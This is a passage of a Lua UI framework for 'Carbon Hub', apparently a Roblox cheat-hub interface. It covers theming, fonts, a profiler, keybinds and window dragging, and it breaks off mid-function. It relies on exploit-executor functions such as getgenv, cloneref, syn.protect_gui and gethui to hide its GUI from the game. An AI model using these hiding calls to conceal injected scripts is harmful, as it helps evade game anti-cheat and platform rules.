--// =========================================================================
--// Carbon Hub UI Framework
--// Sleek Carbon Obsidian Interface
--// =========================================================================

if not game:IsLoaded() then
  game.Loaded:Wait()
end

local protectedCall = pcall
local services, httpService, localPlayer
local CarbonTheme, keyCodes, profiler, carbonState, persistState, isBindingKey
local makeUI, bindColor, roundCorners, makeHeaderBar
local getGradientColors, registerGradient, addBorder, styleAccentText
local listenForKey, addPadding, animate, setVisible, getViewport
local uiScale, activeDrags, smoothMove, makeDraggable
local logoTexture, getUiRoot, sessionTag, carbonGui, uiRoot, CarbonUI, openColorPicker

do
  local cloneRef = cloneref or function(obj) return obj end
  local env = getgenv and getgenv() or {}

  --// Keep hub runtime (CarbonHub) and UI framework (CarbonUI) strictly separate
  if env.CarbonHub and env.CarbonHub.Destroy then
    protectedCall(function() env.CarbonHub.Destroy() end)
  end
  if env.CarbonUI and env.CarbonUI.Destroy then
    protectedCall(function() env.CarbonUI:Destroy() end)
  end

  local protectGuiFn = (syn and syn.protect_gui) or protect_gui
  local getHuiFn = gethui

  services = setmetatable({}, {
    __index = function(tbl, serviceName)
      local svc = cloneRef(game:GetService(serviceName))
      rawset(tbl, serviceName, svc)
      return svc
    end,
  })

  local userInput = services.UserInputService
  local runSvc = services.RunService
  local tweenSvc = services.TweenService
  local netStats = services.Stats
  httpService = services.HttpService
  localPlayer = services.Players.LocalPlayer

  local colorWhite = Color3.new(1, 1, 1)
  local colorBlack = Color3.new(0, 0, 0)

  CarbonTheme = {
    Name = "Carbon Hub",
    Version = "v2.0",
    Base = Color3.fromRGB(7, 10, 18),
    Raised = Color3.fromRGB(11, 15, 26),
    Inset = Color3.fromRGB(16, 22, 36),
    Stroke = Color3.fromRGB(32, 46, 74),
    Hover = Color3.fromRGB(22, 33, 56),
    Sel = Color3.fromRGB(20, 36, 62),
    Accent = Color3.fromRGB(115, 195, 255),
    Accent2 = Color3.fromRGB(85, 165, 245),
    Text = Color3.fromRGB(238, 245, 255),
    SubText = Color3.fromRGB(136, 158, 190),
    Corner = 14,
    Pad = 10,
    Font = Enum.Font.Gotham,
    FontMed = Enum.Font.GothamMedium,
    FontBold = Enum.Font.GothamBold,
    FontBlack = Enum.Font.GothamBlack,
    FontFamily = "Gotham",
    LogoAssetId = "130754959134411",
    RagdollAssetId = "90219076786818",
    LogoStyle = "carbon",
  }

  --// Font presets (multi-weight Gotham default)
  local enumFonts = {}
  for _, item in ipairs(Enum.Font:GetEnumItems()) do
    enumFonts[item.Name] = item
  end

  keyCodes = {}
  for _, kc in ipairs(Enum.KeyCode:GetEnumItems()) do
    keyCodes[kc.Name] = kc
  end

  local function buildFontPreset(name, regName, medName, boldName, blackName)
    local reg = enumFonts[regName] or Enum.Font.Gotham
    local med = enumFonts[medName] or reg
    local bold = enumFonts[boldName] or med
    return {
      Name = name,
      reg = reg,
      med = med,
      bold = bold,
      black = enumFonts[blackName] or bold,
    }
  end

  local fontPresets = {
    buildFontPreset("Gotham", "Gotham", "GothamMedium", "GothamBold", "GothamBlack"),
    buildFontPreset("Ubuntu", "Ubuntu", "Ubuntu", "Ubuntu", "Ubuntu"),
    buildFontPreset("Source Sans", "SourceSans", "SourceSansSemibold", "SourceSansBold", "SourceSansBlack"),
    buildFontPreset("Arial", "Arial", "Arial", "ArialBold", "ArialBold"),
    buildFontPreset("Roboto", "Roboto", "Roboto", "Roboto", "Roboto"),
    buildFontPreset("Roboto Mono", "RobotoMono", "RobotoMono", "RobotoMono", "RobotoMono"),
    buildFontPreset("Nunito", "Nunito", "Nunito", "Nunito", "Nunito"),
    buildFontPreset("Merriweather", "Merriweather", "Merriweather", "Merriweather", "Merriweather"),
    buildFontPreset("Oswald", "Oswald", "Oswald", "Oswald", "Oswald"),
    buildFontPreset("Code", "Code", "Code", "Code", "Code"),
    buildFontPreset("Highway", "Highway", "Highway", "Highway", "Highway"),
    buildFontPreset("Garamond", "Garamond", "Garamond", "Garamond", "Garamond"),
    buildFontPreset("Fantasy", "Fantasy", "Fantasy", "Fantasy", "Fantasy"),
    buildFontPreset("Antique", "Antique", "Antique", "Antique", "Antique"),
  }

  local fontBindings = setmetatable({}, { __mode = "k" })
  local currentFont = fontPresets[1]
  local fontRoleByEnum = {}

  local function refreshFontStyles()
    fontRoleByEnum = {}
    local function addRole(enumVal, role)
      if typeof(enumVal) == "EnumItem" and fontRoleByEnum[enumVal] == nil then
        fontRoleByEnum[enumVal] = role
      end
    end
    addRole(CarbonTheme.Font, "reg")
    addRole(CarbonTheme.FontMed, "med")
    addRole(CarbonTheme.FontBold, "bold")
    addRole(CarbonTheme.FontBlack, "black")
  end
  refreshFontStyles()

  local function applyFontToLabel(label, fontVal)
    if typeof(fontVal) == "EnumItem" then
      label.Font = fontVal
    elseif fontVal ~= nil then
      label.FontFace = fontVal
    end
  end

  --// Performance profiler
  do
    local metricsByName = {}
    local metricsList = {}
    local prof = {
      Enabled = false,
      Capacity = 64,
      Limit = 256,
      Generation = 0,
      Build = {},
    }

    function prof:Register(label, kind)
      assert(type(label) == "string" and #label > 0, "Profile label is required")
      local mode = kind == "sync" and "sync" or "elapsed"
      local existing = metricsByName[label]
      if existing then
        if existing.Kind ~= mode then
          existing.Kind = "mixed"
        end
        return existing
      end
      if #metricsList >= self.Limit then
        return nil
      end
      local entry = {
        Name = label,
        Kind = mode,
        Values = {},
        Head = 0,
        Sum = 0,
        Samples = 0,
        Calls = 0,
        Errors = 0,
        LastSeen = nil,
      }
      metricsByName[label] = entry
      metricsList[#metricsList + 1] = entry
      return entry
    end

    function prof:Measure(label, duration, kind)
      if not self.Enabled then
        return
      end
      local entry = self:Register(label, kind)
      if not entry then
        return
      end
      local ms = math.max(0, tonumber(duration) or 0) * 1000
      entry.Calls += 1
      entry.LastSeen = os.clock()
      entry.Head = entry.Head % self.Capacity + 1
      local prev = entry.Values[entry.Head]
      entry.Sum = entry.Sum - (prev or 0) + ms
      entry.Values[entry.Head] = ms
      entry.Samples = math.min(entry.Samples + 1, self.Capacity)
      return entry
    end

    function prof:Wrap(label, fn, kind)
      assert(type(fn) == "function", "Profile callback must be a function")
      assert(self:Register(label, kind), "Profile registration failed")
      return function(...)
        if not self.Enabled then
          return fn(...)
        end
        local started = os.clock()
        local res = table.pack(pcall(fn, ...))
        local entry = self:Measure(label, os.clock() - started, kind)
        if not res[1] then
          if entry then
            entry.Errors += 1
          end
          error(res[2], 0)
        end
        return table.unpack(res, 2, res.n)
      end
    end

    function prof:SetEnabled(state)
      local flag = state == true
      if self.Enabled ~= flag then
        self.Generation += 1
      end
      self.Enabled = flag
    end

    function prof:Reset()
      self.Generation += 1
      for _, entry in ipairs(metricsList) do
        entry.Values = {}
        entry.Head = 0
        entry.Sum = 0
        entry.Samples = 0
        entry.Calls = 0
        entry.Errors = 0
        entry.LastSeen = nil
      end
    end

    local function formatMetric(entry, now, mode)
      local age = entry.LastSeen and math.max(0, now - entry.LastSeen) or nil
      local status = entry.Calls == 0 and "unmeasured"
        or (not prof.Enabled and "paused")
        or (age > 5 and "idle" or "active")
      local out = {
        Name = entry.Name,
        Kind = entry.Kind,
        Samples = entry.Samples,
        Calls = entry.Calls,
        Errors = entry.Errors,
        LastSeen = entry.LastSeen,
        Age = age,
        Recording = prof.Enabled,
        Status = status,
      }
      if entry.Samples > 0 then
        out.MeanMs = math.max(0, entry.Sum / entry.Samples)
        out.LastMs = entry.Values[entry.Head]
        if mode == nil or mode == "P95Ms" then
          local sorted = table.clone(entry.Values)
          table.sort(sorted)
          out.P95Ms = sorted[math.max(1, math.ceil(entry.Samples * 0.95))]
          out.MaxMs = sorted[entry.Samples]
        elseif mode == "MaxMs" then
          local peak = 0
          for _, v in ipairs(entry.Values) do
            peak = math.max(peak, v)
          end
          out.MaxMs = peak
        end
      end
      return out
    end

    function prof:Snapshot(mode)
      local now = os.clock()
      local out = table.create(#metricsList)
      for i, entry in ipairs(metricsList) do
        out[i] = formatMetric(entry, now, mode)
      end
      return out
    end

    function prof:Detail(label)
      local entry = metricsByName[label]
      return entry and formatMetric(entry, os.clock()) or nil
    end

    profiler = prof
  end

  --// Runtime UI state
  carbonState = {
    alive = true,
    connections = {},
    cleanups = {},
    themeBindings = {},
    dropdownRefreshers = {},
    controls = {},
    gradients = {},
    keyBindings = {},
    keybindData = {},
    keybindCounts = {},
    windowControls = {},
    savedWindows = {},
    minSizes = setmetatable({}, { __mode = "k" }),
    surfaceKeys = { Base = true, Raised = true, Inset = true, Hover = true, Sel = true },
    seeThroughAlpha = 0,
    guiLocked = false,
    guiLockCallbacks = {},
    guiLockHandler = nil,
    activeFlyout = nil,
    activeColorPicker = nil,
    watermarkMetrics = nil,
    _subModalZ = 28,
    _inHotkey = false,
    _cfgHotkeyAt = {},
  }
  persistState = nil
  isBindingKey = false

  local function trackConn(conn)
    carbonState.connections[#carbonState.connections + 1] = conn
    return conn
  end

  --// Global keyboard hotkey dispatcher
  trackConn(userInput.InputBegan:Connect(function(input, gameProcessed)
    if gameProcessed or isBindingKey or input.UserInputType ~= Enum.UserInputType.Keyboard then
      return
    end
    carbonState._inHotkey = true
    for i = 1, #carbonState.keyBindings do
      local binding = carbonState.keyBindings[i]
      if binding.key == input.KeyCode then
        if CarbonUI then
          CarbonUI._lastKeyCode = input.KeyCode
          CarbonUI._lastKeyAt = os.clock()
        end
        protectedCall(binding.fn)
      end
    end
    carbonState._inHotkey = false
  end))

  --// See-through transparency & text stroke contrast
  local transparentSurfaces = setmetatable({}, { __mode = "k" })
  local solidSurfaces = setmetatable({}, { __mode = "k" })
  local strokedLabels = setmetatable({}, { __mode = "k" })

  local function computeSurfaceAlpha(baseAlpha)
    local t = carbonState.seeThroughAlpha or 0
    return t + baseAlpha * (1 - t)
  end

  local function registerTransparentSurface(guiObj)
    if transparentSurfaces[guiObj] or solidSurfaces[guiObj] then
      return
    end
    local rec = { normal = guiObj.BackgroundTransparency, writing = false, applied = guiObj.BackgroundTransparency }
    transparentSurfaces[guiObj] = rec
    local function applyAlpha()
      rec.writing = true
      rec.applied = computeSurfaceAlpha(rec.normal)
      guiObj.BackgroundTransparency = rec.applied
      rec.writing = false
    end
    rec.apply = applyAlpha
    rec.conn = trackConn(guiObj:GetPropertyChangedSignal("BackgroundTransparency"):Connect(function()
      if rec.writing or math.abs(guiObj.BackgroundTransparency - rec.applied) < 1e-6 then
        return
      end
      rec.normal = guiObj.BackgroundTransparency
      applyAlpha()
    end))
    applyAlpha()
  end

  local function markSolidSurface(guiObj)
    solidSurfaces[guiObj] = true
    local rec = transparentSurfaces[guiObj]
    if not rec then
      return guiObj
    end
    transparentSurfaces[guiObj] = nil
    rec.conn:Disconnect()
    guiObj.BackgroundTransparency = rec.normal
    return guiObj
  end

  local function updateLabelStroke(label)
    local gui = carbonState.screenGui
    if not gui or not label:IsDescendantOf(gui) then
      return
    end
    local t = carbonState.seeThroughAlpha or 0
    local strokeAlpha = t <= 0.35 and 1 or (1 - 0.65 * math.clamp((t - 0.35) / 0.5, 0, 1))
    if not strokedLabels[label] then
      if strokeAlpha >= 1 or label.TextStrokeTransparency < 1 then
        return
      end
      strokedLabels[label] = true
      label.TextStrokeColor3 = colorBlack
    end
    label.TextStrokeTransparency = strokeAlpha
  end

  local function setSeeThroughPercent(pct)
    carbonState.seeThroughAlpha = math.clamp(tonumber(pct) or 0, 0, 100) / 100
    for obj, rec in pairs(transparentSurfaces) do
      if obj.Parent then
        rec.apply()
      end
    end
    for lbl in pairs(fontBindings) do
      if lbl.Parent then
        updateLabelStroke(lbl)
      end
    end
  end

  --// Button hover & press feedback
  local function attachButtonFeedback(surface, hitArea)
    hitArea = hitArea or surface
    if hitArea:GetAttribute("CarbonHubButtonFeedback") then
      return
    end
    hitArea:SetAttribute("CarbonHubButtonFeedback", true)
    hitArea.AutoButtonColor = false
    local fallbackColor = surface.BackgroundColor3
    local hovered, pressed = false, false

    local function repaint()
      if not surface.Parent then
        return
      end
      local tone = surface:GetAttribute("CarbonHubButtonTone")
      local normal = tone and CarbonTheme[tone] or fallbackColor
      local disabled = hitArea:GetAttribute("CarbonHubDisabled") == true
      animate(surface, 0.1, {
        BackgroundColor3 = not disabled and (pressed and CarbonTheme.Sel or hovered and CarbonTheme.Hover) or normal,
      })
    end

    trackConn(hitArea.MouseEnter:Connect(function()
      hovered = true
      repaint()
    end))
    trackConn(hitArea.MouseLeave:Connect(function()
      hovered = false
      pressed = false
      repaint()
    end))
    trackConn(hitArea.InputBegan:Connect(function(input)
      if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
        pressed = true
        repaint()
      end
    end))
    trackConn(userInput.InputEnded:Connect(function(input)
      if pressed and (input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch) then
        pressed = false
        repaint()
      end
    end))
    trackConn(hitArea:GetAttributeChangedSignal("CarbonHubDisabled"):Connect(repaint))
  end

  --// Core instance builders
  makeUI = function(className, props, children)
    local inst = Instance.new(className)
    if props then
      for k, v in next, props, nil do
        if k ~= "Parent" then
          inst[k] = v
        end
      end
      if props.Font ~= nil then
        local role = fontRoleByEnum[props.Font]
        if role then
          fontBindings[inst] = role
          local targetFont = currentFont[role]
          if targetFont ~= props.Font then
            applyFontToLabel(inst, targetFont)
          end
        end
      end
    end
    if children then
      for i = 1, #children do
        children[i].Parent = inst
      end
    end
    if props and props.Parent then
      inst.Parent = props.Parent
      if fontBindings[inst] and (carbonState.seeThroughAlpha or 0) > 0.35 then
        updateLabelStroke(inst)
      end
    end
    if className == "TextButton" and props and props.BackgroundTransparency ~= 1 and props.Text and props.Text ~= "" then
      attachButtonFeedback(inst)
    end
    return inst
  end

  bindColor = function(target, propName, themeKey)
    carbonState.themeBindings[#carbonState.themeBindings + 1] = { target, propName, themeKey }
    target[propName] = CarbonTheme[themeKey]
    if propName == "BackgroundColor3" then
      target:SetAttribute("CarbonHubButtonTone", themeKey)
      if carbonState.surfaceKeys[themeKey] and target:IsA("GuiObject") then
        registerTransparentSurface(target)
      end
    end
    return target
  end

  roundCorners = function(target, radius)
    return makeUI("UICorner", {
      CornerRadius = UDim.new(0, radius or CarbonTheme.Corner),
      Parent = target,
    })
  end

  addPadding = function(target, left, right, top, bottom)
    return makeUI("UIPadding", {
      PaddingLeft = UDim.new(0, left or CarbonTheme.Pad),
      PaddingRight = UDim.new(0, right or left or CarbonTheme.Pad),
      PaddingTop = UDim.new(0, top or 0),
      PaddingBottom = UDim.new(0, bottom or 0),
      Parent = target,
    })
  end

  makeHeaderBar = function(parent, height)
    return makeUI("Frame", {
      Size = UDim2.new(1, 0, 0, height),
      BackgroundTransparency = 1,
      BorderSizePixel = 0,
      ZIndex = 2,
      Parent = parent,
    })
  end

  --// Sleek Carbon Gradient Cache, Borders & Text Gradients
  do
    local cachedA, cachedB, edgeSeq, shimmerSeq
    getGradientColors = function(mode)
      local a, b = CarbonTheme.Accent, CarbonTheme.Accent2
      if a ~= cachedA or b ~= cachedB then
        cachedA, cachedB = a, b
        edgeSeq, shimmerSeq = nil, nil
      end
      if mode == "shimmer" then
        if not shimmerSeq then
          shimmerSeq = ColorSequence.new({
            ColorSequenceKeypoint.new(0, a),
            ColorSequenceKeypoint.new(0.5, b),
            ColorSequenceKeypoint.new(1, a),
          })
        end
        return shimmerSeq
      end
      if not edgeSeq then
        edgeSeq = ColorSequence.new(a, b)
      end
      return edgeSeq
    end
  end

  registerGradient = function(gradient, mode)
    carbonState.gradients[#carbonState.gradients + 1] = { gradient, mode }
    return gradient
  end

  addBorder = function(target, thickness, useGradient)
    local thick = thickness or 1
    local gradActive = (useGradient == true) or (thick >= 1.2)
    local stroke = makeUI("UIStroke", {
      Thickness = thick,
      Color = gradActive and colorWhite or CarbonTheme.Stroke,
      ApplyStrokeMode = Enum.ApplyStrokeMode.Border,
      LineJoinMode = Enum.LineJoinMode.Round,
      Parent = target,
    })
    if gradActive then
      registerGradient(makeUI("UIGradient", {
        Rotation = 25,
        Color = getGradientColors("edge"),
        Parent = stroke,
      }), "edge")
    else
      bindColor(stroke, "Color", "Stroke")
    end
    return stroke
  end

  styleAccentText = function(label)
    label.TextColor3 = colorWhite
    if not label:FindFirstChildOfClass("UIGradient") then
      registerGradient(makeUI("UIGradient", {
        Name = "CarbonTextGradient",
        Rotation = 0,
        Color = getGradientColors("edge"),
        Parent = label,
      }), "edge")
    end
  end

  --// Procedural Geometric Carbon Emblem (zero external image)
  local function createCarbonLogo(parent, size)
    local box = makeUI("Frame", {
      Size = UDim2.fromOffset(size, size),
      BackgroundColor3 = CarbonTheme.Inset,
      BorderSizePixel = 0,
      Parent = parent,
    })
    bindColor(box, "BackgroundColor3", "Inset")
    roundCorners(box, math.max(7, math.floor(size * 0.34)))
    addBorder(box, 1.4, true)

    local glyph = makeUI("TextLabel", {
      AnchorPoint = Vector2.new(0.5, 0.5),
      Position = UDim2.new(0.5, 0, 0.5, -1),
      Size = UDim2.fromScale(1, 1),
      BackgroundTransparency = 1,
      Font = Enum.Font.GothamBlack,
      Text = "C",
      TextSize = math.floor(size * 0.68),
      TextColor3 = colorWhite,
      ZIndex = (parent.ZIndex or 1) + 1,
      Parent = box,
    })
    styleAccentText(glyph)
    return box
  end

  --// Drawn Vector Icons (monitor, signal, arrow-down, arrow-up)
  local VECTOR_ICONS = {
    monitor = {
      rects = { { 2, 3, 20, 14, 2 } },
      lines = { { 8, 21, 16, 21 }, { 12, 17, 12, 21 } },
    },
    signal = {
      lines = { { 5, 21, 5, 15 }, { 12, 21, 12, 9 }, { 19, 12, 19, 3 } },
    },
    ["arrow-down"] = {
      lines = { { 12, 5, 12, 19 }, { 19, 12, 12, 19 }, { 12, 19, 5, 12 } },
    },
    ["arrow-up"] = {
      lines = { { 5, 12, 12, 5 }, { 12, 5, 19, 12 }, { 12, 19, 12, 5 } },
    },
  }

  local function drawMetricIcon(parent, iconName, sizePx, themeKey)
    local spec = VECTOR_ICONS[iconName]
    if not spec then
      return makeUI("Frame", { Size = UDim2.fromOffset(sizePx, sizePx), BackgroundTransparency = 1, Parent = parent })
    end
    local sc = (sizePx or 16) / 24
    local strokePx = 2 * sc
    local z = parent.ZIndex
    local holder = makeUI("Frame", {
      Name = "MetricIcon_" .. iconName,
      Size = UDim2.fromOffset(24 * sc, 24 * sc),
      BackgroundTransparency = 1,
      BorderSizePixel = 0,
      ZIndex = z,
      Parent = parent,
    })
    for _, l in ipairs(spec.lines or {}) do
      local dx, dy = l[3] - l[1], l[4] - l[2]
      local seg = makeUI("Frame", {
        Name = "IconLine",
        AnchorPoint = Vector2.new(0.5, 0.5),
        Position = UDim2.fromOffset((l[1] + l[3]) * sc / 2, (l[2] + l[4]) * sc / 2),
        Size = UDim2.fromOffset(math.sqrt(dx * dx + dy * dy) * sc + strokePx, strokePx),
        Rotation = math.deg(math.atan2(dy, dx)),
        BorderSizePixel = 0,
        ZIndex = z,
        Parent = holder,
      })
      bindColor(seg, "BackgroundColor3", themeKey)
      roundCorners(seg, strokePx / 2)
    end
    for _, r in ipairs(spec.rects or {}) do
      local box = makeUI("Frame", {
        Name = "IconRect",
        Position = UDim2.fromOffset(r[1] * sc, r[2] * sc),
        Size = UDim2.fromOffset(r[3] * sc, r[4] * sc),
        BackgroundTransparency = 1,
        BorderSizePixel = 0,
        ZIndex = z,
        Parent = holder,
      })
      roundCorners(box, r[5] * sc)
      bindColor(makeUI("UIStroke", {
        ApplyStrokeMode = Enum.ApplyStrokeMode.Border,
        LineJoinMode = Enum.LineJoinMode.Round,
        Thickness = strokePx,
        Parent = box,
      }), "Color", themeKey)
    end
    return holder
  end

  --// Keybind capture
  listenForKey = function(onCaptured)
    isBindingKey = true
    local conn = nil
    local finished = false
    local function complete(kc, cancelled)
      if finished then
        return
      end
      finished = true
      if conn then
        conn:Disconnect()
        conn = nil
      end
      onCaptured(kc, cancelled)
      task.defer(function()
        isBindingKey = false
      end)
    end
    conn = userInput.InputBegan:Connect(function(input)
      if input.UserInputType ~= Enum.UserInputType.Keyboard then
        return
      end
      if input.KeyCode == Enum.KeyCode.Escape or input.KeyCode == Enum.KeyCode.Backspace then
        complete(nil, false)
      else
        complete(input.KeyCode, false)
      end
    end)
    task.delay(10, function()
      complete(nil, true)
    end)
    return function()
      complete(nil, true)
    end
  end

  local function createInlineKeybindBtn(parentRow, callback, xOffset, labelText)
    local bindKeyName = nil
    if labelText then
      carbonState.keybindCounts[labelText] = (carbonState.keybindCounts[labelText] or 0) + 1
      bindKeyName = labelText .. "#" .. carbonState.keybindCounts[labelText]
    end
    local entry = { key = nil, fn = callback, name = bindKeyName }
    carbonState.keyBindings[#carbonState.keyBindings + 1] = entry

    local btn = makeUI("TextButton", {
      AnchorPoint = Vector2.new(1, 0.5),
      Position = UDim2.new(1, xOffset or -44, 0.5, 0),
      Size = UDim2.new(0, 28, 0, 20),
      Font = CarbonTheme.FontBold,
      Text = "",
      TextColor3 = CarbonTheme.Accent,
      TextSize = 9,
      BorderSizePixel = 0,
      Parent = parentRow,
    })
    markSolidSurface(btn)
    bindColor(btn, "BackgroundColor3", "Base")
    bindColor(btn, "TextColor3", "Accent")
    roundCorners(btn, 7)
    addBorder(btn, 1, true)

    if bindKeyName and carbonState.keybindData[bindKeyName] then
      entry.key = carbonState.keybindData[bindKeyName]
      btn.Text = entry.key.Name:sub(1, 4)
    end

    local waiting = false
    local cancelFn = nil
    trackConn(btn.MouseButton1Click:Connect(function()
      if waiting then
        cancelFn()
        return
      end
      waiting = true
      btn.Text = "..."
      cancelFn = listenForKey(function(kc, timedOut)
        waiting = false
        cancelFn = nil
        if timedOut then
          btn.Text = entry.key and entry.key.Name:sub(1, 4) or ""
        elseif kc == nil then
          entry.key = nil
          btn.Text = ""
          if bindKeyName then
            carbonState.keybindData[bindKeyName] = nil
          end
          if persistState then persistState() end
        else
          entry.key = kc
          btn.Text = kc.Name:sub(1, 4)
          if bindKeyName then
            carbonState.keybindData[bindKeyName] = kc
          end
          if persistState then persistState() end
        end
      end)
    end))
    return btn
  end

  --// Animation, visibility & viewport math
  local activeTweens = setmetatable({}, { __mode = "k" })
  animate = function(target, duration, props, easingStyle)
    local prev = activeTweens[target]
    if prev then
      prev:Cancel()
    end
    local tw = tweenSvc:Create(
      target,
      TweenInfo.new(duration or 0.15, easingStyle or Enum.EasingStyle.Quad, Enum.EasingDirection.Out),
      props
    )
    activeTweens[target] = tw
    tw:Play()
    return tw
  end

  setVisible = function(target, vis)
    if target then
      target.Visible = vis == true
    end
  end

  getViewport = function()
    local cam = workspace.CurrentCamera
    return cam and cam.ViewportSize or Vector2.new(1280, 720)
  end

  --// Drag & pointer tracking engine
  activeDrags = {}
  local pointerTrackers = {}
  local trackedWindows = {}

  smoothMove = function(target, goalPos)
    local cur = activeDrags[target]
    if cur then
      cur.target = goalPos
    else
      local p = target.Position
      activeDrags[target] = { target = goalPos, x = p.X.Offset, y = p.Y.Offset }
    end
  end

  trackConn(runSvc.RenderStepped:Connect(function(dt)
    local alpha = 1 - math.exp(-22 * math.max(dt, 0))
    for target, rec in pairs(activeDrags) do
      if target.Parent then
        rec.x += (rec.target.X.Offset - rec.x) * alpha
        rec.y += (rec.target.Y.Offset - rec.y) * alpha
        target.Position = UDim2.new(rec.target.X.Scale, rec.x, rec.target.Y.Scale, rec.y)
      else
        activeDrags[target] = nil
      end
    end
    local mousePos = userInput:GetMouseLocation()
    for binding, ptr in pairs(pointerTrackers) do
      if ptr.UserInputType == Enum.UserInputType.Touch then
        binding.fire(ptr)
      else
        binding.fire({ Position = mousePos })
      end
    end
  end))

  trackConn(userInput.InputEnded:Connect(function(input)
    for binding, ptr in pairs(pointerTrackers) do
      if ptr == input or (input.UserInputType == Enum.UserInputType.MouseButton1 and ptr.UserInputType == Enum.UserInputType.MouseButton1) then
        pointerTrackers[binding] = nil
      end
    end
  end))

  local function clampBounds(x, y, absSize)
    local sc = math.max(uiScale and uiScale.Scale or 1, 0.01)
    local rootOrigin = uiRoot and uiRoot.AbsolutePosition or Vector2.zero
    local rootSize = uiRoot and uiRoot.AbsoluteSize or getViewport()
    local pad = 8 * sc
    local minX, minY = rootOrigin.X + pad, rootOrigin.Y + pad
    local maxX = math.max(minX, rootOrigin.X + rootSize.X - absSize.X - pad)
    local maxY = math.max(minY, rootOrigin.Y + rootSize.Y - absSize.Y - pad)
    return math.clamp(x, minX, maxX), math.clamp(y, minY, maxY)
  end

  local function clampTargetToScreen(frame, handle)
    local guard = handle or frame
    local dragState = activeDrags[frame]
    activeDrags[frame] = nil
    if not (frame and frame.Parent and guard and guard.Parent and frame.Visible) then
      return
    end
    local absSize = frame.AbsoluteSize
    if absSize.X <= 0 or absSize.Y <= 0 then
      return
    end
    local sc = math.max(uiScale and uiScale.Scale or 1, 0.01)
    local absPos = frame.AbsolutePosition

    local minConstraint = carbonState.minSizes[frame]
    if minConstraint and not frame:GetAttribute("CarbonHubFullH") and not activeTweens[frame] then
      local sz = frame.Size
      if sz.X.Scale == 0 and sz.Y.Scale == 0 then
        local view = uiRoot and uiRoot.AbsoluteSize or getViewport()
        local maxW = math.max(1, math.floor(view.X / sc - 16))
        local maxH = math.max(1, math.floor(view.Y / sc - 16))
        local clampedW = math.clamp(sz.X.Offset, math.min(minConstraint[1], maxW), maxW)
        local clampedH = math.clamp(sz.Y.Offset, math.min(minConstraint[2], maxH), maxH)
        if clampedW ~= sz.X.Offset or clampedH ~= sz.Y.Offset then
          frame.Size = UDim2.fromOffset(clampedW, clampedH)
          local newAbs = Vector2.new(clampedW, clampedH) * sc
          absPos += frame.AnchorPoint * (absSize - newAbs)
          absSize = newAbs
        end
      end
    end

    local cx, cy = clampBounds(absPos.X, absPos.Y, absSize)
    local dx, dy = cx - absPos.X, cy - absPos.Y
    if dx ~= 0 or dy ~= 0 then
      local p = frame.Position
      frame.Position = UDim2.new(p.X.Scale, p.X.Offset + dx / sc, p.Y.Scale, p.Y.Offset + dy / sc)
    end
    if dragState and dragState.save and persistState then
      persistState()
    end
  end

  local function clampAllWindows()
    local n = #trackedWindows
    local i = 1
    while i <= n do
      local rec = trackedWindows[i]
      if not (rec and rec.frame and rec.frame.Parent) then
        trackedWindows[i] = trackedWindows[n]
        trackedWindows[n] = nil
        n -= 1
      else
        clampTargetToScreen(rec.frame, rec.handle)
        i += 1
      end
    end
  end

  local clampScheduled = false
  local function scheduleLayoutClamp()
    if clampScheduled then
      return
    end
    clampScheduled = true
    task.defer(function()
      runSvc.Heartbeat:Wait()
      clampScheduled = false
      clampAllWindows()
    end)
  end
  carbonState.cleanups[#carbonState.cleanups + 1] = clampAllWindows

  local activeDragSessions = {}
  trackConn(userInput.InputChanged:Connect(function(input)
    local t = input.UserInputType
    if t ~= Enum.UserInputType.MouseMovement and t ~= Enum.UserInputType.Touch then
      return
    end
    for sess in next, activeDragSessions, nil do
      sess.move(input)
    end
    for bnd in next, pointerTrackers, nil do
      bnd.fire(input)
    end
  end))

  trackConn(userInput.InputEnded:Connect(function(input)
    local shouldSave = false
    for sess in next, activeDragSessions, nil do
      if input == sess.dragInput then
        if input.UserInputType == Enum.UserInputType.Touch then
          sess.move(input)
        end
        sess.dragInput = nil
        activeDragSessions[sess] = nil
        local rec = activeDrags[sess.frame]
        if rec then
          rec.save = true
        else
          shouldSave = true
        end
        local h = sess.handle
        if h then
          task.delay(0.2, function()
            if not sess.dragInput and h.Parent and h:GetAttribute("CarbonHubDragged") then
              h:SetAttribute("CarbonHubDragged", false)
            end
          end)
        end
      end
    end
    if shouldSave and persistState then
      persistState()
    end
  end))

  makeDraggable = function(target, handle)
    local h = handle or target
    trackedWindows[#trackedWindows + 1] = { frame = target, handle = h }
    local sess
    sess = {
      dragInput = nil,
      frame = target,
      handle = h,
      move = function(input)
        local di = sess.dragInput
        if not di then
          return
        end
        if di.UserInputType == Enum.UserInputType.Touch then
          if input ~= di then
            return
          end
        elseif input.UserInputType ~= Enum.UserInputType.MouseMovement then
          return
        end
        local delta = input.Position - sess.startInputPos
        if delta.Magnitude > (di.UserInputType == Enum.UserInputType.Touch and 12 or 5) then
          h:SetAttribute("CarbonHubDragged", true)
        end
        local rawX = sess.startFrame.X + delta.X
        local rawY = sess.startFrame.Y + delta.Y
        local cx, cy = clampBounds(rawX, rawY, sess.frameSize)
        local sc = math.max(uiScale and uiScale.Scale or 1, 0.01)
        smoothMove(target, UDim2.new(
          sess.startPos.X.Scale,
          sess.startPos.X.Offset + (delta.X + cx - rawX) / sc,
          sess.startPos.Y.Scale,
          sess.startPos.Y.Offset + (delta.Y + cy - rawY) / sc
        ))
      end,
    }
    trackConn(h.InputBegan:Connect(function(input)
      if carbonState.guiLocked or sess.dragInput then
        return
      end
      if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
        activeDrags[target] = nil
        sess.dragInput = input
        sess.startInputPos = input.Position
        sess.startPos = target.Position
        sess.startFrame = target.AbsolutePosition
        sess.frameSize = target.AbsoluteSize
        h:SetAttribute("CarbonHubDragged", false)
        activeDragSessions[sess] = true
      end
    end))

    local function deferClamp()
      task.spawn(function()
        for _ = 1, 20 do
          if not (target and target.Parent) then
            return
          end
          if target.Visible and h.AbsoluteSize.Y > 0 then
            break
          end
          runSvc.Heartbeat:Wait()
        end
        clampTargetToScreen(target, h)
      end)
    end
    trackConn(target:GetPropertyChangedSignal("AbsoluteSize"):Connect(function()
      if target.Visible then
        deferClamp()
      end
    end))
    if target.Visible then
      deferClamp()
    end
  end

  local function attachPointerDrag(area, onDrag)
    local binding = {
      fire = function(ptr)
        local ap, as = area.AbsolutePosition, area.AbsoluteSize
        if as.X <= 0 or as.Y <= 0 then
          return
        end
        local fx = math.clamp((ptr.Position.X - ap.X) / as.X, 0, 1)
